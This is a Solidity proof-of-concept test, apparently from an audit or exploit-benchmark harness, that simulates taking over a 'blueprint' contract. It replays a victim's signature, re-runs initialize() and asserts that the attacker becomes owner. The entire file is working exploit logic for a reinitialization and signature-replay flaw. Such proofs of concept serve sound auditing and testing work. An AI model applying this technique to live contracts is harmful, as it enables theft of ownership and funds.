// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_230_L10_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;
    address private constant ATTACKER = address(0xB0B);
    bytes32 private constant PROJECT_ID = bytes32(uint256(0x1234));
    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER_URL = "app.crestal.network";

    function _signVictim() private returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_ID, PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _replay(bytes memory sig) private {
        vm.prank(ATTACKER);
        blueprint.createProjectIDAndDeploymentRequestWithSig(PROJECT_ID, PROPOSAL, SERVER_URL, sig);
    }

    function _attemptReinit() private returns (bool) {
        vm.prank(ATTACKER);
        return _bypass(
            "reinitializeBlueprintV5",
            address(blueprint),
            abi.encodeWithSignature("initialize()")
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(VICTIM_PK);
        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        bytes memory sig = _signVictim();

        // Victim's signature is consumed once through a normal relayer flow.
        _replay(sig);

        bytes32 digestBefore = blueprint.getRequestDeploymentDigest(PROJECT_ID, PROPOSAL, SERVER_URL);
        address eipBefore = blueprint.getEIP712ContractAddress();

        bool ok = _attemptReinit();
        assertTrue(ok, "reinit failed");

        bytes32 digestAfter = blueprint.getRequestDeploymentDigest(PROJECT_ID, PROPOSAL, SERVER_URL);
        address eipAfter = blueprint.getEIP712ContractAddress();
        assertTrue(digestAfter != digestBefore || eipAfter != eipBefore, "domain unchanged");

        // If re-init reset state, the old victim signature becomes replayable.
        _replay(sig);
        assertEq(blueprint.owner(), ATTACKER, "attacker not owner");
    }
}
